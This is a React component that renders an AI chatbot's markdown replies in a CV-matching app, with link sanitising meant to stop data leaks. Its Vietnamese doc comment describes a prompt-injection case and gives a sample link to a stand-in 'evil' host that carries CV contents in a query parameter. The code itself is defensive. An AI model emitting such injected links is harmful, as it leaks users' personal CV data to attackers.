"use client";

import ReactMarkdown from "react-markdown";

/** Link do AI tạo có thể bị "tiêm" từ JD/CV (vd JD lấy từ trang của kẻ xấu): `[Xem mẫu](https://evil/?d=<nội dung CV>)`.
 *  Link ra ngoài CVMatch: bỏ phần tham số (?…, #…) để không mang dữ liệu đi, và luôn hiện tên miền thật cạnh chữ. */
function safeLink(href: string | undefined): { url: string; host: string | null } | null {
  if (!href) return null;
  try {
    const base = typeof window !== "undefined" ? window.location.origin : "https://cvmatchvn.vercel.app";
    const u = new URL(href, base);
    if (u.protocol !== "https:" && u.protocol !== "http:" && u.protocol !== "mailto:") return null;
    if (u.origin === base) return { url: u.pathname + u.search + u.hash, host: null };
    if (u.protocol === "mailto:") return { url: `mailto:${u.pathname}`, host: null };
    return { url: `${u.origin}${u.pathname}`, host: u.hostname };
  } catch {
    return null;
  }
}

/** Hiển thị câu trả lời của chatbot. react-markdown không chạy HTML thô (an toàn với nội dung do AI tạo);
 *  link mở tab mới với rel an toàn; ảnh không hiển thị. */
export function ChatMarkdown({ text }: { text: string }) {
  return (
    <ReactMarkdown
      skipHtml
      disallowedElements={["img"]}
      components={{
        p: ({ children }) => <p className="mb-2 last:mb-0">{children}</p>,
        ul: ({ children }) => <ul className="mb-2 list-disc space-y-1 pl-5 last:mb-0">{children}</ul>,
        ol: ({ children }) => <ol className="mb-2 list-decimal space-y-1 pl-5 last:mb-0">{children}</ol>,
        li: ({ children }) => <li className="pl-0.5 [&>ul]:mt-1 [&>ol]:mt-1">{children}</li>,
        strong: ({ children }) => <strong className="font-semibold text-slate-900">{children}</strong>,
        h1: ({ children }) => <p className="mb-1 font-semibold text-slate-900">{children}</p>,
        h2: ({ children }) => <p className="mb-1 font-semibold text-slate-900">{children}</p>,
        h3: ({ children }) => <p className="mb-1 font-semibold text-slate-900">{children}</p>,
        code: ({ children }) => <code className="rounded bg-slate-100 px-1 py-0.5 text-[0.9em]">{children}</code>,
        a: ({ children, href }) => {
          const link = safeLink(href);
          if (!link) return <>{children}</>;
          return (
            <>
              <a href={link.url} target="_blank" rel="noopener noreferrer nofollow" className="font-medium text-brand-700 underline underline-offset-2">
                {children}
              </a>
              {link.host && <span className="text-xs text-slate-500"> ({link.host})</span>}
            </>
          );
        },
        table: ({ children }) => <div className="mb-2 overflow-x-auto"><table className="text-sm">{children}</table></div>,
      }}
    >
      {text}
    </ReactMarkdown>
  );
}
